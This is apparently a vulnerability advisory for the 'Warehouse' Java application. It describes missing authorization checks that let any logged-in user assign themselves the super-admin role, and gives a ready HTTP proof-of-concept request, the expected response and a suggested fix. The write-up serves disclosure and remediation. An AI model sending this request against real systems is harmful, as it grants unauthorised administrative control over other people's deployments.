# Warehouse — Arbitrary Role Assignment (WH-VULN-003)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | Improper Access Control |
| CWE | CWE-269 |
| Auth | Any logged-in user |

## Summary

`saveUserRole` / `saveRolePermission` have no authz. A normal user can attach role id=1 (超级管理员) to themselves.

## Code

`UserController.saveUserRole`, `RoleController.saveRolePermission`.  
`sys_role` id=1 = super admin (see `warehouse.sql`).

## PoC

```http
POST /user/saveUserRole?uid=4&ids=1 HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=SESSION_AFTER_LISI_LOGIN
Connection: close


```

Expected: `{"code":200,"msg":"分配成功"}`

## Impact

RBAC bypass. Stacks with WH-VULN-001 for full admin.

## Fix

`@RequiresPermissions("user:selectRole")`. Restrict which `uid` the caller may edit.

## References

- `POC_VERIFICATION_REPORT.md` §3

## Evidence (auto-captured)

![WH-VULN-003-saveUserRole.png](./screenshots/WH-VULN-003-saveUserRole.png)
